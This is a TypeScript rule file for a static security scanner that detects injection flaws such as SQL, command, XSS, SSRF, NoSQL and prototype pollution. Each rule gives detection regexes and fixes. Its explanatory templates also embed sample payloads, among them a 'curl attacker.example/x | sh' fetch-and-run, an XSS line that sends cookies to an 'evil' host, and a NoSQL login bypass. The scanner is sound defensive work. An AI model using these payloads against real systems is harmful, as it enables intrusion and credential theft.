/**
 * CyberShield rule category: injection vulnerabilities.
 * SQL injection, command injection, code execution, XSS, path traversal,
 * deserialization, SSRF, template/header/LDAP/XPath and NoSQL injection.
 */
import type { RuleDefinition } from '../types';

export const injectionRules: RuleDefinition[] = [
  {
    id: 'CS2001',
    name: 'SQL injection via string concatenation',
    category: 'injection',
    severity: 'critical',
    confidence: 'high',
    cwe: 'CWE-89',
    owasp: 'A03:2021 – Injection',
    description:
      'A SQL statement is assembled by concatenating or interpolating a value into the query string instead of binding it as a parameter.',
    impact:
      'An attacker can alter the query structure to read arbitrary tables (credential dumps), modify data, escalate privileges, and in many deployments execute operating-system commands via stacked queries.',
    remediation:
      'Use parameterised queries / prepared statements so the driver treats input strictly as data, and apply least-privilege DB accounts.',
    references: ['https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html'],
    scope: 'window',
    windowRadius: 2,
    patterns: [
      /["'`][^"'`]*\b(?:SELECT|INSERT|UPDATE|DELETE|WHERE|FROM|JOIN|UNION)\b[^"'`]*["'`]\s*(?:\+|\+\=|%)/i,
      /\b(?:SELECT|INSERT|UPDATE|DELETE|WHERE|FROM|JOIN|UNION)\b[\s\S]{0,200}?\$\{[^}]+\}/i,
      /\bf["'][^"'`]*\b(?:SELECT|INSERT|UPDATE|DELETE|WHERE|FROM|JOIN|UNION)\b[^"'`]*\{/i,
      /\b(?:SELECT|INSERT|UPDATE|DELETE|WHERE|FROM|JOIN|UNION)\b[\s\S]{0,200}?\+\s*[A-Za-z_]\w*/i,
      /[A-Za-z_]\w*\s*\+\s*["'`][^"'`]*\b(?:WHERE|AND|OR|VALUES|SET|LIKE)\b/i,
    ],
    exclude: [/\b(?:bind_param|bindValue|bindParam|prepare|placeholder|:param|\$\{\d|%\s*\(\s*params)/i],
    fixExample: `// Vulnerable:  const q = "SELECT * FROM users WHERE email = '" + email + "'";
// Fixed — parameterised query:
const stmt = await db.prepare('SELECT * FROM users WHERE email = ?');
const user = await stmt.get(email);`,
    exploitTemplate:
      'Because the query on {file}:{line} embeds `{matched}` directly, an attacker can submit a payload such as \' OR 1=1 -- and rewrite the statement. Depending on DB privileges this yields full table reads, writes, or OS command execution.',
  },
  {
    id: 'CS2002',
    name: 'OS command injection',
    category: 'injection',
    severity: 'critical',
    confidence: 'high',
    cwe: 'CWE-78',
    owasp: 'A03:2021 – Injection',
    description:
      'An operating-system shell command is built from a runtime value and executed (exec/spawn/system/popen/subprocess).',
    impact:
      'Complete host compromise: the attacker runs arbitrary binaries as the service user, opens reverse shells, and pivots into the internal network.',
    remediation:
      'Avoid the shell entirely — call the executable with an argument array (execFile/spawn with shell:false) and validate input against an allow-list.',
    references: ['https://owasp.org/www-community/attacks/Command_Injection'],
    scope: 'window',
    windowRadius: 3,
    patterns: [
      /\b(?:child_process\.)?(?:exec|execSync|spawn|spawnSync|execFile|execFileSync)\s*\(/,
      /\bos\.(?:system|popen|execv|spawn)\s*\(/,
      /\bsubprocess\.(?:call|run|Popen|check_output|check_call)\s*\(/,
      /\bRuntime\.getRuntime\(\)\.exec\s*\(/,
      /\bshell_exec\s*\(|\bpopen\s*\(/,
    ],
    require: [/\+\s*[A-Za-z_$]|\$\{|["'`][^"'`]*\$\{|\b(?:shell\s*:\s*true)/i],
    exclude: [/\b(?:allowlist|allow-list|sanitiz|escapeShell)/i],
    fixExample: `// Vulnerable:  exec('ping ' + host);
// Fixed — argument vector, no shell:
import { execFile } from 'node:child_process';
execFile('ping', ['-c', '4', host], (err, stdout) => { /* ... */ });`,
    exploitTemplate:
      'The command executed at {file}:{line} incorporates `{matched}`. A payload such as ; curl attacker.example/x | sh is interpreted by the shell, giving the attacker arbitrary code execution on the host.',
  },
  {
    id: 'CS2003',
    name: 'Code injection via eval / dynamic code execution',
    category: 'injection',
    severity: 'critical',
    confidence: 'high',
    cwe: 'CWE-94',
    owasp: 'A03:2021 – Injection',
    description: 'Untrusted data is passed to eval(), new Function(), or a string-based timer callback.',
    impact: 'The attacker escapes into the interpreter and runs arbitrary JavaScript in the process — data theft, session hijacking, or remote code execution.',
    remediation: 'Remove dynamic evaluation; use real parsing (JSON.parse), switch dispatch, or a sandboxed interpreter if a plugin language is truly required.',
    references: ['https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_objects/eval'],
    scope: 'window',
    windowRadius: 2,
    patterns: [/\beval\s*\(/, /\bnew\s+Function\s*\(/, /\bsetTimeout\s*\(\s*["'`]/, /\bsetInterval\s*\(\s*["'`]/],
    require: [/\+\s*[A-Za-z_$]|\$\{|\(\s*(?:input|data|expr|code|user|req|request|payload|arg|cmd|src|json)/i],
    fixExample: `// Vulnerable:  const result = eval(userInput);
// Fixed — interpret data, not code:
const config = JSON.parse(userInput);
const handler = handlers[config.action];`,
    exploitTemplate:
      'The dynamic evaluation at {file}:{line} executes attacker-supplied source. A payload such as require("child_process").exec("…") runs with the privileges of the service.',
  },
  {
    id: 'CS2004',
    name: 'Cross-site scripting via HTML sink',
    category: 'injection',
    severity: 'high',
    confidence: 'high',
    cwe: 'CWE-79',
    owasp: 'A03:2021 – Injection',
    description:
      'A value is written into the DOM through an HTML-injection sink (innerHTML, outerHTML, document.write, dangerouslySetInnerHTML, insertAdjacentHTML).',
    impact: 'Stored or reflected XSS lets an attacker execute script in other users’ sessions — session theft, account takeover and malware distribution.',
    remediation: 'Render with textContent / framework-escaped bindings; if HTML is required, sanitise with a vetted library (DOMPurify) with a strict allow-list.',
    references: ['https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html'],
    scope: 'window',
    windowRadius: 2,
    patterns: [
      /\binnerHTML\s*(?:\+?=)/,
      /\bouterHTML\s*=/,
      /\bdocument\.write(?:ln)?\s*\(/,
      /\bdangerouslySetInnerHTML\s*[=:]/,
      /\binsertAdjacentHTML\s*\(/,
      /\bjQuery\s*\(|\$\([^)]*\)\.html\s*\(/,
    ],
    require: [/\+\s*[A-Za-z_$]|\$\{|\(\s*[A-Za-z_$]\w*\s*[,)]|\[\s*(?:query|search|params|user|comment|name|title|value|input)/i],
    fixExample: `// Vulnerable:  el.innerHTML = '<b>' + user.name + '</b>';
// Fixed — text node, no HTML parsing:
el.textContent = user.name;`,
    exploitTemplate:
      'The sink at {file}:{line} parses `{matched}` as HTML. A payload such as <img src=x onerror=fetch("//evil/"+document.cookie)> executes in every victim’s browser, enabling session hijacking.',
  },
  {
    id: 'CS2005',
    name: 'Path traversal in file operation',
    category: 'injection',
    severity: 'high',
    confidence: 'medium',
    cwe: 'CWE-22',
    owasp: 'A01:2021 – Broken Access Control',
    description:
      'A file path is built from a runtime value or contains explicit ../ traversal sequences, allowing access outside the intended directory.',
    impact: 'Attackers can read /etc/passwd, application source, private keys, or overwrite files outside the web root (RCE via configuration/script replacement).',
    remediation: 'Canonicalise with path.resolve, verify the result stays inside an allow-listed base directory, and reject null bytes and traversal sequences.',
    references: ['https://owasp.org/www-community/attacks/Path_Traversal'],
    scope: 'window',
    windowRadius: 2,
    patterns: [
      /["'`][^"'`]*\.\.[/\\][^"'`]*["'`]/,
      /\b(?:readFile|writeFile|createReadStream|createWriteStream|sendFile|download|open|path\.join|path\.resolve)\s*\(/,
    ],
    require: [/\+\s*[A-Za-z_$]|\$\{|\(\s*(?:path|file|dir|folder|name|filename|target|url|resource|page|template)/i],
    exclude: [/\b(?:sanitiz|normaliz|allowlist|allow-list|basename\()/i],
    fixExample: `import path from 'node:path';
const base = path.resolve(__dirname, 'uploads');
const target = path.resolve(base, requestedName);
if (!target.startsWith(base + path.sep)) throw new Error('Illegal path');`,
    exploitTemplate:
      'The file operation at {file}:{line} trusts `{matched}`. A request for ../../config/secrets.env escapes the intended folder and discloses sensitive files, or writes outside the sandbox.',
  },
  {
    id: 'CS2006',
    name: 'Unsafe deserialization',
    category: 'injection',
    severity: 'critical',
    confidence: 'high',
    cwe: 'CWE-502',
    owasp: 'A08:2021 – Software and Data Integrity Failures',
    description:
      'Data is deserialised with a format capable of instantiating objects/code (pickle, yaml.load, unserialize, Marshal, Java ObjectInputStream).',
    impact: 'Deserialising untrusted data frequently yields remote code execution because the format can reconstruct arbitrary classes with attacker-controlled state.',
    remediation: 'Use safe formats (JSON) or safe loaders (yaml.safe_load); for Java use filtered ObjectInputFilter; never unpickle untrusted input.',
    references: ['https://owasp.org/www-community/vulnerabilities/Deserialization_of_untrusted_data'],
    scope: 'window',
    windowRadius: 2,
    patterns: [
      /\bpickle\.(?:loads?|Unpickler)\s*\(/,
      /\byaml\.load\s*\(/,
      /\bunserialize\s*\(/,
      /\bMarshal\.load\s*\(/,
      /\bnew\s+ObjectInputStream\b/,
      /\bJSON\.pickle\b|\bmarshal\.loads\s*\(/,
    ],
    exclude: [/safe_?load|SafeLoader|safeLoader|AllowedClasses|ObjectInputFilter/i],
    fixExample: `// Vulnerable:  const obj = pickle.loads(payload);
// Fixed — data-only format:
const obj = JSON.parse(payload);`,
    exploitTemplate:
      'The deserialiser at {file}:{line} reconstructs objects from attacker-controlled bytes. Crafting a payload (e.g. Python pickle __reduce__ or a YAML !python/object tag) executes arbitrary code during load.',
  },
  {
    id: 'CS2007',
    name: 'Server-side template injection',
    category: 'injection',
    severity: 'high',
    confidence: 'medium',
    cwe: 'CWE-1336',
    description: 'A template string that is compiled at runtime is built from a runtime value (render_template_string, Template(), handlebars.compile).',
    impact: 'Template engines often execute arbitrary expressions — SSTI escalates to remote code execution (e.g. {{config.__class__.__init__.__globals__…}}).',
    remediation: 'Compile templates from static files only; never interpolate user input into template source — pass it as a template variable instead.',
    scope: 'window',
    windowRadius: 2,
    patterns: [
      /\brender_template_string\s*\(/,
      /\b(?:jinja2\.)?Template\s*\(/,
      /\bhandlebars\.compile\s*\(/,
      /\bMustache\.render\s*\(/,
      /\bfrom_string\s*\(/,
    ],
    require: [/\+\s*[A-Za-z_$]|\$\{|\(\s*[A-Za-z_$]\w*\s*[,)]|\bf["']/i],
    fixExample: `// Vulnerable:  res.render(templateString);
// Fixed — static template + data variables:
res.render('profile', { username: req.params.username });`,
    exploitTemplate:
      'The runtime-compiled template at {file}:{line} evaluates expressions supplied by the requester, turning a benign-looking template field into server-side code execution.',
  },
  {
    id: 'CS2008',
    name: 'HTTP response header injection',
    category: 'injection',
    severity: 'medium',
    confidence: 'medium',
    cwe: 'CWE-113',
    description: 'A response header value is built from a runtime value, allowing CR/LF smuggling.',
    impact: 'Attackers can inject arbitrary headers, split the response to poison caches, or set session cookies (session fixation).',
    remediation: 'Strip \\r and \\n from header values, or use a library API that rejects control characters.',
    scope: 'window',
    windowRadius: 2,
    patterns: [
      /\b(?:res|response)\.setHeader\s*\(/,
      /\bheaders\s*\[\s*["'][^"']+["']\s*\]\s*=/,
      /\badd_header\s*\(/,
      /\bheader\s*\(\s*["'][^"']+["']\s*,/,
    ],
    require: [/%0d|%0a|\\r|\\n|\+\s*[A-Za-z_$]|\$\{|\(\s*(?:value|val|input|user|name|redirect|url|next)/i],
    fixExample: `const safe = String(value).replace(/[\\r\\n]/g, '');
res.setHeader('X-Custom', safe);`,
    exploitTemplate:
      'The header assignment at {file}:{line} embeds `{matched}`. Injecting %0d%0a lets an attacker append Set-Cookie or Location headers, enabling cache poisoning and session fixation.',
  },
  {
    id: 'CS2009',
    name: 'SSRF: request URL built from runtime value',
    category: 'injection',
    severity: 'high',
    confidence: 'medium',
    cwe: 'CWE-918',
    owasp: 'A10:2021 – Server-Side Request Forgery',
    description: 'An outbound HTTP request is made to a URL assembled from user-influenced data.',
    impact: 'The server becomes a proxy into internal networks and cloud metadata endpoints (169.254.169.254), exposing credentials and internal services.',
    remediation: 'Allow-list destinations, block link-local/private ranges, and resolve+validate the IP before connecting; disable redirects.',
    references: ['https://owasp.org/www-community/attacks/Server_Side_Request_Forgery'],
    scope: 'window',
    windowRadius: 2,
    patterns: [
      /\b(?:fetch|axios\.(?:get|post|request)|got|node-fetch)\s*\(/,
      /\brequests\.(?:get|post|request|head)\s*\(/,
      /\b(?:urllib\.request\.urlopen|http\.(?:get|request)|HttpClient)\s*\(/,
      /\b(?:curl_exec|file_get_contents)\s*\(/,
    ],
    require: [/(?:url|uri|endpoint|host|target|webhook|redirect|next|dest|path|fetch_url)/i, /\+\s*[A-Za-z_$]|\$\{|["'`][^"'`]*\$\{/],
    exclude: [/allowlist|allow-list|isPrivate|ssrfGuard/i],
    fixExample: `const allowed = new Set(['api.partner.example']);
const target = new URL(userProvidedUrl);
if (!allowed.has(target.hostname)) throw new Error('Destination not allowed');`,
    exploitTemplate:
      'The request at {file}:{line} targets `{matched}` controlled by the caller. Pointing it at http://169.254.169.254/latest/meta-data/ or an internal admin panel turns the service into an SSRF pivot.',
  },
  {
    id: 'CS2010',
    name: 'LDAP injection',
    category: 'injection',
    severity: 'high',
    confidence: 'medium',
    cwe: 'CWE-90',
    description: 'An LDAP filter is concatenated from runtime input.',
    impact: 'An attacker can alter the filter to match every entry (authentication bypass) or extract directory contents character by character.',
    remediation: 'Escape LDAP special characters (RFC 4515) or use parameterised APIs provided by the directory client.',
    scope: 'window',
    windowRadius: 2,
    patterns: [/\bldap\.(?:search|bind|find)\s*\(/, /\bldapsearch\b/, /\bLdapConnection\b.*\bSearch/],
    require: [/\+\s*[A-Za-z_$]|\$\{|["'`][^"'`]*\(/],
    fixExample: `import { escapeFilterValue } from 'ldapjs';
const filter = \`(uid=\${escapeFilterValue(username)})\`;`,
    exploitTemplate:
      'The LDAP filter at {file}:{line} embeds `{matched}`. A payload of *)(uid=*) or admin)(|(password=* matches unintended entries and bypasses directory-based authentication.',
  },
  {
    id: 'CS2011',
    name: 'XPath injection',
    category: 'injection',
    severity: 'high',
    confidence: 'medium',
    cwe: 'CWE-643',
    description: 'An XPath query is built by concatenating user input.',
    impact: 'XPath injection bypasses authentication queries and can enumerate the whole XML document.',
    remediation: 'Use parameterised XPath APIs or escape quotes/operators in the input before interpolation.',
    scope: 'window',
    windowRadius: 2,
    patterns: [/\bXPath(?:Expression|Select|Navigator|Document)\b/, /\bxpath\.select\s*\(/, /\bSelectNodes\s*\(/],
    require: [/\+\s*[A-Za-z_$]|\$\{|["'`][^"'`]*\(/],
    fixExample: `// Escape quotes before building the query, or use a parameterised API.
const safe = username.replace(/["']/g, '');`,
    exploitTemplate:
      'The XPath expression at {file}:{line} includes `{matched}`. A payload of \' or \'1\'=\'1 matches every node, defeating XML-based access control.',
  },
  {
    id: 'CS2012',
    name: 'NoSQL injection via untrusted query object',
    category: 'injection',
    severity: 'high',
    confidence: 'medium',
    cwe: 'CWE-943',
    owasp: 'A03:2021 – Injection',
    description:
      'A MongoDB/Mongoose query or update is built from request data: the request object is passed as the filter, spread into it, used as an uncast field value, or used as the value of a query operator such as $where, $ne, $gt or $regex.',
    impact:
      'Request bodies and query strings can carry objects, not just strings. An attacker sends {"password": {"$ne": null}} to bypass a login check, uses $gt/$regex to enumerate or extract data, or injects JavaScript through $where.',
    remediation:
      'Build filters field by field from validated, type-cast values (String(), Number(), a schema validator), never from the raw request object. Strip operator keys with mongo-sanitize / express-mongo-sanitize or enable Mongoose sanitizeFilter, and never use $where with user input.',
    references: [
      'https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05.6-Testing_for_NoSQL_Injection',
      'https://mongoosejs.com/docs/api/mongoose.html#Mongoose.prototype.sanitizeFilter()',
    ],
    scope: 'window',
    windowRadius: 2,
    patterns: [
      // The request object (or a JSON.parse of it) is the filter / update itself.
      /\.(?:find|findOne|findById|findOneAndUpdate|findOneAndDelete|findOneAndReplace|updateOne|updateMany|deleteOne|deleteMany|replaceOne|countDocuments|exists|distinct|where|aggregate)\s*\(\s*(?:JSON\.parse\s*\(\s*)?(?:ctx\.request|req|request|ctx)\.(?:body|query|params)\b(?:\.[A-Za-z_$][\w$]*)*\s*[,)]/,
      // The request object used as the update / replacement document.
      /\.(?:updateOne|updateMany|findOneAndUpdate|findByIdAndUpdate|replaceOne|findOneAndReplace)\s*\([^;]*?,\s*(?:ctx\.request|req|request|ctx)\.(?:body|query|params)\b(?:\.[A-Za-z_$][\w$]*)*\s*[,)]/,
      // A query operator whose value is an expression (not a literal or an explicit cast).
      /["']?\$(?:where|ne|eq|gt|gte|lt|lte|in|nin|regex|expr|function|accumulator)["']?\s*:\s*(?!(?:String|Number|parseInt|parseFloat|Boolean)\s*\()(?:[A-Za-z_$][\w$]*)(?:\.[A-Za-z_$][\w$]*)*/,
      // A filter field taken from the request without a cast ({ email: req.body.email }).
      /\.(?:find|findOne|findOneAndUpdate|findOneAndDelete|findOneAndReplace|updateOne|updateMany|deleteOne|deleteMany|replaceOne|countDocuments|exists)\s*\(\s*\{[^}]*?[\w$'"]\s*:\s*(?:ctx\.request|req|request|ctx)\.(?:body|query|params)\b/,
      // Request data spread into a query object.
      /\.\.\.\s*(?:ctx\.request|req|request|ctx)\.(?:body|query|params)\b/,
    ],
    require: [
      /\b(?:ctx\.request|req|request|ctx)\.(?:body|query|params|cookies)\b/,
      /\.(?:find|findOne|findById|findOneAndUpdate|findByIdAndUpdate|findOneAndDelete|findOneAndReplace|updateOne|updateMany|deleteOne|deleteMany|replaceOne|countDocuments|exists|distinct|where|aggregate)\s*\(|["']?\$(?:where|ne|eq|gt|gte|lt|lte|in|nin|regex|expr|function|accumulator)["']?\s*:/,
    ],
    exclude: [/\b(?:mongo-?sanitize|mongoSanitize|sanitizeFilter|sanitize\s*\()/i],
    fixExample: `// Vulnerable:  const user = await User.findOne(req.body);
// Vulnerable:  db.collection('users').find({ $where: req.query.q });
// Fixed — build the filter from validated, cast fields:
const user = await User.findOne({ email: String(req.body.email) });
// …and/or strip operator keys globally:
mongoose.set('sanitizeFilter', true);`,
    exploitTemplate:
      'The query at {file}:{line} uses `{matched}` straight from the request. Sending a JSON body such as {"email": "admin@example.com", "password": {"$ne": null}} matches any password and bypasses authentication; $regex or $where payloads let the attacker extract or brute-force data.',
  },
  {
    id: 'CS2013',
    name: 'Open redirect via request input',
    category: 'injection',
    severity: 'medium',
    confidence: 'medium',
    cwe: 'CWE-601',
    owasp: 'A01:2021 – Broken Access Control',
    description:
      'A server-side or browser redirect destination is derived from request parameters or body input without validating it against an allow-list or enforcing a safe relative path.',
    impact:
      'Attackers can craft links on a trusted origin that bounce victims to a phishing site, steal OAuth authorization codes or tokens via Referer/redirect flows, or bypass client- and server-side trust assumptions.',
    remediation:
      'Validate redirect targets against an explicit allow-list of destinations or hosts, or accept only relative paths that start with a single "/" (rejecting "//", backslashes, and absolute URLs). In Django, use url_has_allowed_host_and_scheme().',
    references: [
      'https://cheatsheetseries.owasp.org/cheatsheets/Unvalidated_Redirects_and_Forwards_Cheat_Sheet.html',
      'https://cwe.mitre.org/data/definitions/601.html',
    ],
    scope: 'window',
    windowRadius: 3,
    patterns: [
      // Express / Koa-style res.redirect(...) and response.redirect(...), skipping pure static literals.
      /\b(?:res|response)\.redirect\s*\(\s*(?:30[12378]\s*,\s*)?(?!(?:'[^']*'|"[^"]*")\s*(?:\)|,\s*\d))(?=\S)/,
      // Next.js NextResponse.redirect(...)
      /\bNextResponse\.redirect\s*\(\s*(?!(?:'[^']*'|"[^"]*")\s*(?:\)|,\s*\d))(?=\S)/,
      // Flask / Django redirect(...)
      /(?<![.\w$])redirect\s*\(\s*(?!(?:'[^']*'|"[^"]*")\s*(?:\)|,\s*(?:code\s*=)?\d))(?=\S)/,
      // Browser location assignments and navigation helpers, skipping static string literals.
      /\b(?:window\.|document\.)?location(?:\.href)?\s*=(?!=)\s*(?!(?:'[^']*'|"[^"]*")\s*(?:;|$|\n))(?=\S)/,
      /\b(?:window\.|document\.)?location\.(?:assign|replace)\s*\(\s*(?!(?:'[^']*'|"[^"]*")\s*\))(?=\S)/,
    ],
    require: [
      /(?:\b(?:req|request|ctx)\.(?:query|body|params|headers|cookies|GET|POST|args|form|values|nextUrl\.searchParams)\b|\b(?:searchParams|params)\.(?:get|getAll)\s*\(|\bURLSearchParams\b|\blocation\.search\b)/,
    ],
    exclude: [
      /\b(?:allowlist|allow_list|allowed\w*|safe(?:_?urls?|_?paths?|_?redirects?|_?hosts?|_?origins?))\.(?:has|includes)\s*\(\s*([A-Za-z_$][\w$]*)\s*\)[\s\S]{0,120}(?:\bredirect\s*\(\s*(?:30[12378]\s*,\s*)?\1\s*[,)]|\blocation(?:\.href)?\s*=\s*\1\b|\blocation\.(?:assign|replace)\s*\(\s*\1\s*\))/i,
      /\b([A-Za-z_]\w*)\s+in\s+(?:ALLOWED_\w+|ALLOWLIST|SAFE_\w+)\b[\s\S]{0,120}\bredirect\s*\(\s*\1\s*[,)]/,
      /\b([A-Za-z_$][\w$]*)\.startsWith\s*\(\s*['"]\/['"]\s*\)\s*(?:&&|\|\|)\s*!?\s*\1\.startsWith\s*\(\s*['"]\/\/['"]\s*\)[\s\S]{0,120}(?:\bredirect\s*\(\s*(?:30[12378]\s*,\s*)?\1\s*[,)]|\blocation(?:\.href)?\s*=\s*\1\b|\blocation\.(?:assign|replace)\s*\(\s*\1\s*\))/i,
      /\b([A-Za-z_]\w*)\.startswith\s*\(\s*['"]\/['"]\s*\)[\s\S]{0,40}\1\.startswith\s*\(\s*['"]\/\/['"]\s*\)[\s\S]{0,120}\bredirect\s*\(\s*\1\s*[,)]/i,
      /\burl_has_allowed_host_and_scheme\s*\(\s*([A-Za-z_]\w*)\b[\s\S]{0,120}\bredirect\s*\(\s*\1\s*[,)]/,
      /\b(?:isSafeRedirect|isValidRedirect|isRelativePath|isLocalUrl|is_safe_url)\s*\(\s*([A-Za-z_$][\w$]*)\s*\)[\s\S]{0,120}(?:\bredirect\s*\(\s*(?:30[12378]\s*,\s*)?\1\s*[,)]|\blocation(?:\.href)?\s*=\s*\1\b|\blocation\.(?:assign|replace)\s*\(\s*\1\s*\))/i,
    ],
    fixExample: `// Vulnerable:  res.redirect(req.query.next);
// Fixed — allow-list or single-slash relative path check:
const ALLOWED = new Set(['/dashboard', '/settings', '/account']);
const next = String(req.query.next ?? '/');
const target = ALLOWED.has(next) ? next : '/';
return res.redirect(target);`,
    exploitTemplate:
      'The redirect at {file}:{line} passes `{matched}` straight from request input. An attacker can send a victim a trusted link containing ?next=https://evil.example/login to redirect them to a credential-harvesting page or capture OAuth redirect parameters.',
  },
  {
    id: 'CS2014',
    name: 'Prototype pollution via untrusted object merge',
    category: 'injection',
    severity: 'high',
    confidence: 'medium',
    cwe: 'CWE-1321',
    owasp: 'A08:2021 – Software and Data Integrity Failures',
    description:
      'Untrusted request data is merged into an existing object or written via an attacker-controlled property key without blocking __proto__, constructor, or prototype keys.',
    impact:
      'An attacker can supply keys such as __proto__.isAdmin or constructor.prototype.polluted to mutate Object.prototype across the Node.js process, leading to privilege escalation, logic bypasses, denial of service, or remote code execution via gadget chains.',
    remediation:
      'Use Object.create(null) or Map for dynamic dictionaries, copy only explicitly allow-listed keys, or reject "__proto__", "constructor", and "prototype" before merging or assigning dynamic properties.',
    references: [
      'https://cheatsheetseries.owasp.org/cheatsheets/Prototype_Pollution_Prevention_Cheat_Sheet.html',
      'https://cwe.mitre.org/data/definitions/1321.html',
    ],
    scope: 'window',
    windowRadius: 2,
    patterns: [
      // Object.assign into an existing object from request data (skipping Object.create(null) and fresh {} targets).
      /\bObject\.assign\s*\(\s*(?!Object\.create\s*\(\s*null\s*\)|\{\s*\})[^,]+,\s*[^)]*\b(?:ctx\.request|req|request|ctx)\.(?:body|query|params)\b/,
      // Deep-merge helpers receiving request data directly.
      /(?:\b(?:_|lodash)\.)?(?:merge|mergeWith|defaultsDeep|deepmerge|deepMerge)\s*\(\s*(?!Object\.create\s*\(\s*null\s*\))[^,]+,\s*[^)]*\b(?:ctx\.request|req|request|ctx)\.(?:body|query|params)\b/,
      // Merge / Object.assign fed a variable bound directly to request data in the same window.
      /\b(?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*=\s*(?:ctx\.request|req|request|ctx)\.(?:body|query|params)\b[\s\S]{0,160}(?:\bObject\.assign|(?:\b(?:_|lodash)\.)?(?:merge|mergeWith|defaultsDeep|deepmerge|deepMerge))\s*\(\s*(?!Object\.create\s*\(\s*null\s*\)|\{\s*\})[^,]+,\s*[^)]*\b\1\b/,
      // Computed-key assignment indexed directly by request input.
      /\b[A-Za-z_$][\w$]*(?:\.[A-Za-z_$][\w$]*)*\s*\[\s*(?:ctx\.request|req|request|ctx)\.(?:body|query|params)\b[^\]]*\]\s*=(?!=)/,
      // Computed-key assignment using a key variable sourced from request input in the same window.
      /\b(?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*=\s*(?:ctx\.request|req|request|ctx)\.(?:body|query|params)\b[\s\S]{0,160}\[\s*\1\s*\]\s*=(?!=)/,
    ],
    require: [/\b(?:ctx\.request|req|request|ctx)\.(?:body|query|params)\b/],
    exclude: [
      /\bObject\.create\s*\(\s*null\s*\)/,
      /['"](?:__proto__|constructor|prototype)['"]/,
      /\b(?:allowedKeys|allowlist|allow_list|ALLOWED_KEYS)\b/i,
    ],
    fixExample: `// Vulnerable:  _.merge(config, req.body);
// Fixed — copy only explicitly allow-listed keys:
const ALLOWED_KEYS = new Set(['theme', 'locale']);
for (const [key, value] of Object.entries(req.body ?? {})) {
  if (!ALLOWED_KEYS.has(key)) continue;
  config[key] = value;
}`,
    exploitTemplate:
      'The merge or property write at {file}:{line} consumes `{matched}` directly from request data. Sending JSON such as {"__proto__": {"isAdmin": true}} can pollute Object.prototype and alter security checks across the running process.',
  },
];
